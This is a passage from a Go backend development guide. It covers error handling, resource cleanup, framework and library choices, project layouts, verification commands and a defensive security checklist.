- Cancellation: derive from the request context; work that must outlive the request uses `context.WithoutCancel(ctx)` plus its own `context.WithTimeout`. Shutdown: `signal.NotifyContext(ctx, os.Interrupt, syscall.SIGTERM)`, then `srv.Shutdown(shutdownCtx)` with a fresh `context.WithTimeout(context.Background(), 20*time.Second)` (the signal context is already cancelled), then wait for workers.
- Tests: `goleak.VerifyTestMain(m)` (`go.uber.org/goleak`) fails on leftover goroutines; `synctest.Test(t, func(t *testing.T) { ... })` (1.25+) runs timers and sleeps on a fake clock.

## Errors and resources

- Return errors; add context with `fmt.Errorf("charge order %d: %w", id, err)`. Test with `errors.Is(err, ErrNotFound)` and `errors.As` (or `errors.AsType[*MyErr](err)`, 1.26+), never by comparing `err.Error()` text.
- Never discard: `tx.Commit()`, `rows.Err()`, `f.Close()` on a file you wrote (a failed close is lost data), `w.Flush()`, `json` decode errors, `io.Copy`, `bcrypt.CompareHashAndPassword`, `g.Wait()`.
- Cleanup goes in `defer` directly after the successful acquire: `defer f.Close()`, `defer rows.Close()`, `defer resp.Body.Close()`, `defer cancel()`, `defer mu.Unlock()`, `defer tx.Rollback()` (harmless after `Commit`). A `defer` inside a loop runs only when the function returns: move the loop body into a function.
- A nil `*MyErr` returned as `error` is not `nil`: return the literal `nil`.
- One function turns errors into responses (S16). `errors.Is(err, ErrNotFound)` → 404; `errors.As(err, &tooBig)` with `var tooBig *http.MaxBytesError` → 413; `errors.Is(err, context.DeadlineExceeded)` → 504 (also test `ctx.Err() != nil`: a deadline that expires during a query can come back as the driver's own error, `lib/pq` SQLSTATE `57014`); a failed dependency → 503. Everything else: `slog.ErrorContext(ctx, "request failed", "err", err, "request_id", id)` and a 500 whose body holds only a generic message and the id.

## Frameworks and architecture fit

| Style | Framework | Pick when |
|---|---|---|
| Minimal (default) | `net/http` with the 1.22+ `ServeMux`: `mux.HandleFunc("GET /orders/{id}", h)`, `r.PathValue("id")` | Most APIs and services: no dependency, method and wildcard routing built in |
| Minimal router | `chi` v5 | Route groups and per-group middleware on plain `http.Handler` |
| Batteries-included micro | `gin` v1.12, `echo` v5 (v4 still patched) | The team or codebase already uses it; binding and a middleware catalog are wanted |
| High-performance | `fiber` v3 (on `fasthttp`) | Only when a profile shows `net/http` is the bottleneck: its API is not `net/http`-compatible and it has no built-in HTTP/2 |
| RPC | `connectrpc.com/connect` v1 (gRPC, gRPC-Web and plain HTTP from one handler), `google.golang.org/grpc` v1 | Service-to-service contracts in protobuf; connect when browsers or curl must call it too |
| OpenAPI-first | `huma` v2 (spec generated from Go types, on top of stdlib / chi / gin / echo), `oapi-codegen` v2, `ogen` (code generated from a spec) | The OpenAPI document is a deliverable; request validation comes from the schema |
| Microservice kits | `go-kratos/kratos` v3 (2026-06; v2 code needs its migration guide); `go-kit/kit` (last release 2023) | An organisation standard requires one. Otherwise a layered service on `net/http` or connect is simpler |

Companions: database `pgx` v5 (+ `pgxpool`), `sqlc` (SQL in, typed Go out: the safest default), `sqlx` (last release 2024), ORMs `GORM` v1, `ent`, `bun` · migrations `goose` v3, `golang-migrate` v4, `atlas` · validation `go-playground/validator` v10 · auth `golang-jwt/jwt` v5, `coreos/go-oidc` v3 · wiring: plain constructors in `main`; `go.uber.org/fx` only for very large graphs; `google/wire` was archived 2025-08 · jobs `river`, `asynq` · logs `log/slog` · telemetry OpenTelemetry (`go.opentelemetry.io/otel`) · tests `testing`, `net/http/httptest`, `testcontainers-go` for a real database.

Switch on / watch out:

- **net/http / chi**: nothing is on by default. Add the server timeouts, `http.MaxBytesReader`, `http.NewCrossOriginProtection`, a recover middleware (chi `middleware.Recoverer`), request ids and authentication. chi's `middleware.RealIP` is deprecated (spoofable): use `middleware.ClientIPFromXFF("10.0.0.0/8")` with your proxies' CIDRs, or `middleware.ClientIPFromRemoteAddr` without a proxy, and read with `middleware.GetClientIP(ctx)`. In `httputil.ReverseProxy` set `Rewrite`, not `Director` (deprecated 1.26: a client can strip the headers it adds).
- **gin**: call `gin.SetMode(gin.ReleaseMode)`; call `router.SetTrustedProxies(nil)` or pass the real proxy CIDRs (the default trusts every proxy, so `c.ClientIP()` is spoofable through `X-Forwarded-For`); `c.ShouldBindJSON` neither caps the body nor rejects unknown fields: wrap `c.Request.Body` with `http.MaxBytesReader`; never run `router.Run()` in production, pass the engine to an `http.Server` with timeouts; copy what a goroutine needs out of `*gin.Context` before starting it.
- **fiber**: `c.Body()`, `c.Params()` and header values are reused after the handler returns: copy them or set `fiber.Config{Immutable: true}`; set `ReadTimeout`, `WriteTimeout`, `IdleTimeout` and `BodyLimit` (default 4 MiB) in `fiber.Config`.
- **gRPC**: `grpc.NewClient` (`grpc.Dial` is deprecated); a deadline on every call through the context; server options `grpc.MaxRecvMsgSize`, `grpc.MaxConcurrentStreams`, `grpc.Creds`; authentication in `grpc.ChainUnaryInterceptor`. connect: `connect.WithReadMaxBytes`.
- **GORM**: always `db.WithContext(ctx)`; zero-value fields are skipped by `Updates(struct)`; raw-SQL methods are listed under S1.

Layered service (handler → service → repository):

```text
cmd/api/main.go              # config, wiring, http.Server, graceful shutdown; no logic
internal/
  httpapi/                   # handlers, middleware, request / response DTOs, error mapping
  order/                     # service.go (rules, transactions), repository.go (interface + pgx / sqlc implementation)
  platform/                  # postgres pool, logger, config, HTTP clients
db/migrations/  db/queries/  # goose migrations, sqlc queries
```

Hexagonal (dependencies point inward; `domain` and `app` import no framework and no driver):

```text
cmd/api/main.go              # builds adapters, injects them into app services
internal/
  domain/order/              # entities, value objects, invariants, domain errors
  app/                       # use cases; ports.go declares the interfaces this package needs
  adapters/
    http/                    # inbound: handlers call app use cases
    postgres/                # outbound: implements app ports with pgx / sqlc
```

Define an interface in the package that consumes it, keep it small (one to three methods), and return concrete types from constructors. `internal/` is enforced by the compiler: nothing outside the module can import it.

## Verify

```bash
gofmt -l .                                  # pass: prints nothing
go vet ./...                                # pass: no output
golangci-lint run                           # pass: "0 issues."
go build ./...                              # the type check
go test -race -count=1 ./...                # pass: "ok" per package, no "WARNING: DATA RACE"
go test -coverprofile=cover.out ./... && go tool cover -func=cover.out
go test -run='^$' -fuzz=FuzzParse -fuzztime=30s ./internal/parse   # one fuzz target per run; benchmark and profile: see P1
govulncheck ./...                           # pass: "No vulnerabilities found."
gosec ./...                                 # static security rules (G115 integers, G201 / G202 SQL, G204 exec, G304 paths, G402 TLS)
go mod tidy -diff && go mod verify          # pass: no diff, "all modules verified"
```

A tool that is not installed runs at a pinned version: `go run honnef.co/go/tools/cmd/staticcheck@v0.8.2 ./...`, `go run golang.org/x/vuln/cmd/govulncheck@v1.11.0 ./...`, `go run github.com/securego/gosec/v2/cmd/gosec@v2.31.0 ./...`. If the module proxy is unreachable, say so and give the user the command.

## Checklist

1. No `fmt.Sprintf` or `+` builds SQL; dynamic identifiers come from a map allowlist; every ORM string fragment is a constant. (S1)
2. No `sh -c`; every `exec.CommandContext` has a fixed binary, separate arguments and a context deadline. (S1, P11)
3. The `http.Server` sets `ReadHeaderTimeout`, `ReadTimeout`, `WriteTimeout`, `IdleTimeout`, `MaxHeaderBytes`; every body goes through `http.MaxBytesReader`. (S13)
4. JSON input is decoded strictly (unknown fields and trailing data rejected) and then validated; numbers are parsed at their target width. (S2)
5. File access from request data goes through `os.Root`; no client file name is used as a path; archive extraction has entry and byte caps. (S5)
6. Outbound calls use a shared client with a timeout and a request context; user-supplied URLs use the dialer `Control` check. (S6, P8, P11)
7. Secrets come from `crypto/rand`; passwords use bcrypt or argon2id; secret comparison is constant-time; no `InsecureSkipVerify`. (S9, S10)
8. JWT parsing pins the algorithm and requires `exp`, issuer and audience; every query is scoped by owner or tenant. (S7, S8)
9. Every `rows` and `resp.Body` is closed, `rows.Err()` is checked, no error is discarded, no `err.Error()` reaches a client. (S16, P7)
10. No query or HTTP call inside a loop over growing data; fan-out is bounded with `errgroup.SetLimit` or a semaphore. (P6, P9)
11. The database pool is sized explicitly; `GOMEMLIMIT` is set in containers; pprof is not on the public listener. (P7, P14, S19)
12. `go vet`, `golangci-lint run`, `go test -race ./...` and `govulncheck ./...` were run, and their results are in the report.
